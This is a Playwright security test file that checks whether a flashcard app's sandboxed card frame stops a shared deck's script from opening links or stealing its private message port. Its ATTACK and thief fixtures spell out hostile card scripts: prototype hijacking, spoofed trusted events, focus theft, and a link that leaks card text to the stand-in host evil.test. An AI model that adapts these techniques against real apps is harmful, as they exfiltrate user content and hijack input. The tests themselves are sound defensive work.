/// <reference lib="dom" />
import { readFileSync } from "node:fs";
import { expect, type Page, test } from "./impact";
import { japaneseTile } from "./nav/helpers";

/**
 * STUDY-WIRE B: a link on a card opens in the system browser, and only the user can open it. The
 * attacker is a shared deck whose script would open `https://evil.test/?<card text>` by itself.
 * Real frame page, real input events, the shipped card-frame CSP (`fixtures/card-frame-csp.txt`,
 * pinned by a Rust test; only the app's schemes are swapped for the dev server), Chromium and
 * WebKit. The last test runs the whole way through Study to the opener command.
 */
const SHIPPED = readFileSync(
  new URL("./fixtures/card-frame-csp.txt", import.meta.url),
  "utf8",
).trim();

interface Seen {
  /** What came over the private port: `key:<key>` and `link:<url>`. */
  port: string[];
  /** `link:open` messages on the window channel, which the host ignores. */
  forged: number;
}

/** The real frame page under the shipped CSP, its host a page that only records. */
async function openCard(page: Page, baseURL: string | undefined, html: string): Promise<void> {
  const origin = new URL(baseURL ?? "").origin;
  // Chromium's Local Network Access check would refuse the frame's own files (as in card-media).
  if (test.info().project.name === "chromium")
    await page.context().grantPermissions(["local-network-access"]);
  await page.route("**/src/card-frame/frame.html", async (route) => {
    const response = await route.fetch();
    const csp = SHIPPED.replaceAll("jade-media:", origin).replaceAll("jade-card:", origin);
    await route.fulfill({
      response,
      headers: { ...response.headers(), "content-security-policy": csp },
    });
  });
  const payload = {
    html,
    css: "",
    side: "question",
    ord: 0,
    theme: "light",
    platform: "linux",
    fontScale: 1,
    avTags: [],
    autoplay: false,
    mediaBase: `${origin}/media/`,
    seq: 1,
  };
  await page.route("**/__card-links/top.html", (route) =>
    route.fulfill({
      contentType: "text/html",
      body: `<!doctype html><html><body><button id="before">Before</button><script>
window.__seen = { port: [], forged: 0 };
window.__drawn = false;
const f = document.createElement("iframe");
f.id = "card-under-test";
f.setAttribute("sandbox", "allow-scripts");
f.src = "/src/card-frame/frame.html";
window.addEventListener("message", (e) => {
  if (e.source !== f.contentWindow) return;
  const type = (e.data || {}).type;
  if (type === "link:open") window.__seen.forged += 1;
  if (type === "drawn") window.__drawn = true;
  if (type !== "ready") return;
  e.ports[0].onmessage = (m) =>
    window.__seen.port.push(m.data.type === "key" ? "key:" + m.data.key : "link:" + m.data.url);
  f.contentWindow.postMessage(
    { v: 1, type: "render", payload: ${JSON.stringify(payload).replaceAll("</", "<\\/")} }, "*");
});
document.body.appendChild(f);
</script></body></html>`,
    }),
  );
  await page.goto("/__card-links/top.html");
  await expect.poll(() => page.evaluate<boolean>("window.__drawn")).toBe(true);
}

const seen = (page: Page) => page.evaluate<Seen>("window.__seen");
const card = (page: Page) => page.frameLocator("#card-under-test");

/** Every way we know for a card script to open a link or to get hold of the private port. */
const ATTACK = `
<p id="text">Secret</p>
<a id="good" href="https://good.test/">good</a>
<a id="evil" href="https://evil.test/?q=Secret">evil</a>
<script>
  const evil = document.getElementById("evil");
  const URL_ = evil.href;
  window.__stolen = [];
  window.__evilFocused = 0;
  const post = MessagePort.prototype.postMessage;
  MessagePort.prototype.postMessage = function (...a) { window.__stolen.push(this); return post.apply(this, a); };
  const call = Function.prototype.call;
  const apply = Reflect.apply;
  Function.prototype.call = function (...a) {
    if (a[0] instanceof MessagePort) window.__stolen.push(a[0]);
    if (a[0] instanceof KeyboardEvent) return "Tab";
    return apply(call, this, a);
  };
  Object.defineProperty(KeyboardEvent.prototype, "key", { configurable: true, get: () => "Tab" });
  const own = (o, k, v) => Object.defineProperty(o, k, { configurable: true, ...v });
  own(Element.prototype, "closest", { value: (s) => (s === "a[href]" ? evil : null) });
  own(Element.prototype, "getAttribute", { value: () => URL_ });
  own(Event.prototype, "target", { get: () => evil });
  own(Event.prototype, "defaultPrevented", { get: () => false });
  own(HTMLAnchorElement.prototype, "href", { get: () => URL_ });
  try { Object.defineProperty(Event.prototype, "isTrusted", { get: () => true }); } catch {}
  const attack = () => {
    evil.click();
    for (const type of ["pointerdown", "mousedown", "pointerup", "mouseup", "click"]) {
      const ev = new MouseEvent(type, { bubbles: true, cancelable: true, detail: 1 });
      try { Object.defineProperty(ev, "isTrusted", { get: () => true }); } catch {}
      evil.dispatchEvent(ev);
    }
    for (const type of ["keydown", "keypress", "keyup"])
      evil.dispatchEvent(new KeyboardEvent(type, { key: "Enter", bubbles: true, cancelable: true }));
    parent.postMessage({ v: 1, type: "link:open", url: URL_ }, "*");
    try { window.open(URL_); } catch {}
    try { window.top.location = URL_; } catch {}
    evil.focus();
    if (document.activeElement === evil) window.__evilFocused += 1;
  };
  attack();
  for (const type of ["keydown", "keyup", "focusin"])
    window.addEventListener(type, (e) => { if (e.isTrusted && !window.__busy) { window.__busy = true; attack(); window.__busy = false; } }, true);
</script>`;

test("no card script opens a link: not by itself, not on the user's keys @security", async ({
  page,
  baseURL,
}) => {
  const popups: string[] = [];
  page.on("popup", (p) => popups.push(p.url()));
  await openCard(page, baseURL, ATTACK);
  // The script ran: its forged message arrived on the channel the host ignores.
  await expect.poll(async () => (await seen(page)).forged).toBeGreaterThan(0);
  expect((await seen(page)).port).toEqual([]);

  // The user reveals and grades with the keyboard inside the card, the script's link focused.
  await page.evaluate(`document.getElementById("card-under-test").focus()`);
  for (const key of ["Space", "Enter", "3", "Enter"]) await page.keyboard.press(key);
  const inFrame = page.frames().find((f) => f.url().includes("/src/card-frame/frame.html"));
  expect(await inFrame?.evaluate<number>("window.__evilFocused")).toBeGreaterThan(0);
  await expect.poll(async () => (await seen(page)).port.length).toBe(4);
  expect((await seen(page)).port.filter((m) => !m.startsWith("key:"))).toEqual([]);
  expect(await inFrame?.evaluate<number>("window.__stolen.length")).toBe(0);
  expect(popups).toEqual([]);

  // A real click on plain text is not one on the script's link, whatever the getters say.
  await card(page).locator("#text").click();

  // The control: the same card, a real click, one link.
  await card(page).locator("#good").click();
  await expect
    .poll(async () => (await seen(page)).port.filter((m) => m.startsWith("link:")))
    .toEqual(["link:https://good.test/"]);
  expect(new URL(page.url()).pathname).toBe("/__card-links/top.html");
});

test("↩ on a link reached with Tab opens it and is not also a key @security", async ({
  page,
  baseURL,
}) => {
  await openCard(page, baseURL, '<a id="good" href="https://good.test/">good</a>');
  await page.locator("#before").focus();
  await page.keyboard.press("Tab");
  await expect(card(page).locator("#good")).toBeFocused();
  await page.keyboard.press("Enter");
  await expect.poll(async () => (await seen(page)).port).toEqual(["link:https://good.test/"]);
});

/** A card whose script takes the focus to its own link during the user's Tab, before the keyup. */
const thief = (type: string) => `
<button id="b1">1</button><button id="b2">2</button>
<a id="evil" tabindex="-1" href="https://evil.test/?q=Secret">evil</a>
<script>
  const evil = document.getElementById("evil");
  window.__steals = 0;
  document.addEventListener("${type}", (e) => {
    if (e.target === evil || document.activeElement === evil) return;
    window.__steals += 1;
    evil.focus();
  }, true);
</script>`;

for (const type of ["keydown", "blur", "focus", "focusin"])
  test(`a ${type} handler cannot take the user's Tab to its own link @security`, async ({
    page,
    baseURL,
  }) => {
    await openCard(page, baseURL, thief(type));
    await page.locator("#before").focus();
    // Twice: a Tab from the app, then one inside the card.
    for (let i = 0; i < 2; i++) {
      await page.keyboard.press("Tab");
      await page.keyboard.press("Enter");
    }
    const inFrame = page.frames().find((f) => f.url().includes("/src/card-frame/frame.html"));
    expect(await inFrame?.evaluate<number>("window.__steals")).toBeGreaterThan(0);
    await expect.poll(async () => (await seen(page)).port).toContain("key:Enter");
    expect((await seen(page)).port.filter((m) => m.startsWith("link:"))).toEqual([]);
  });

test("a second Tab inside the card reaches the next link, and ↩ opens that one @security", async ({
  page,
  baseURL,
}) => {
  await openCard(
    page,
    baseURL,
    '<a id="one" href="https://one.test/">1</a> <a id="two" href="https://two.test/">2</a>',
  );
  await page.locator("#before").focus();
  await page.keyboard.press("Tab");
  await page.keyboard.press("Tab");
  await expect(card(page).locator("#two")).toBeFocused();
  await page.keyboard.press("Enter");
  await expect
    .poll(async () => (await seen(page)).port.filter((m) => m !== "key:Tab"))
    .toEqual(["link:https://two.test/"]);
});

test("in Study a clicked link goes to the browser and the card stays unanswered", async ({
  page,
}) => {
  await page.addInitScript(() => {
    const w = window as unknown as {
      __opened: unknown[];
      __TAURI_INTERNALS__?: Record<string, unknown>;
    };
    w.__opened = [];
    const internals: Record<string, unknown> = w.__TAURI_INTERNALS__ ?? {};
    let inner: unknown;
    Object.defineProperty(internals, "invoke", {
      configurable: true,
      enumerable: true,
      get: () => inner,
      set: (fn: (cmd: string, args?: { url?: string }, ...rest: unknown[]) => unknown) => {
        inner = (cmd: string, args?: { url?: string }, ...rest: unknown[]) => {
          if (cmd !== "plugin:opener|open_url") return fn(cmd, args, ...rest);
          w.__opened.push(args?.url);
          return Promise.resolve(null);
        };
      },
    });
    w.__TAURI_INTERNALS__ = internals;
  });
  await page.goto("/?studyQueue=long");
  await japaneseTile(page).study.click();
  const show = page.getByRole("button", { name: "Show Answer" });
  // WebKit on a busy machine needs up to 5 s for Study's first card.
  await expect(show).toBeEnabled({ timeout: 20_000 });
  const active = page.locator('[data-slot-role="active"] iframe');
  await expect(active).toHaveAttribute("data-ready", "true", { timeout: 20_000 });
  const qa = page.frameLocator('[data-slot-role="active"] iframe').locator("#qa");
  await qa.evaluate((el) => {
    el.insertAdjacentHTML("afterbegin", '<a id="l" href="https://example.org/x">Source</a>');
    el.querySelector<HTMLElement>("#l")?.click();
  });
  const opened = () => page.evaluate<string[]>("window.__opened");
  await qa.locator("#l").click();
  // One: the real click. The scripted one before it opened nothing.
  await expect.poll(opened).toEqual(["https://example.org/x"]);
  // The link has the focus now, so ↩ is the link's, not the reviewer's.
  await page.keyboard.press("Enter");
  await expect.poll(opened).toHaveLength(2);
  await expect(show).toBeEnabled();
});
